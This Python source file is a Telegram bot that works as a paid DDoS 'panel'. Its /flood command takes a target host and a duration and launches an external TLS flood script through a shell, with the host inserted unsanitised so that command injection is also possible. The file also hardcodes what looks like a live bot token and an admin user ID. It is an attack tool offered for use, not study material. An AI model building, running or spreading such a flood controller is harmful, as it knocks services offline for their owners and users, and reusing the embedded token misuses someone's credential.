import telebot
import os
import subprocess

TOKEN = "7721616017:AAEyX2SW4CTo6aD-vpEYKb2VFO1cL8tttgI"
ADMIN_IDS = [6033886040]

bot = telebot.TeleBot(TOKEN)

@bot.message_handler(commands=["start"])
def start(message):
    bot.reply_to(
        message,
        "Hello welcome to panel premium\nAdmin x Owner: @tcplegit\nType /flood to start"
    )

@bot.message_handler(commands=["flood"])
def flood(message):
    if message.from_user.id not in ADMIN_IDS:
        return

    args = message.text.split()
    if len(args) != 3:
        bot.reply_to(message, "Usage: /flood <host> <time>")
        return

    host, time = args[1], args[2]

    cmd = f"screen node tls GET {host} {time} 4 32 http.txt --full --debug"
    subprocess.Popen(cmd, shell=True)

    bot.reply_to(
        message,
        f"successsfully send flood to target {host} for {time} second"
    )

bot.infinity_polling()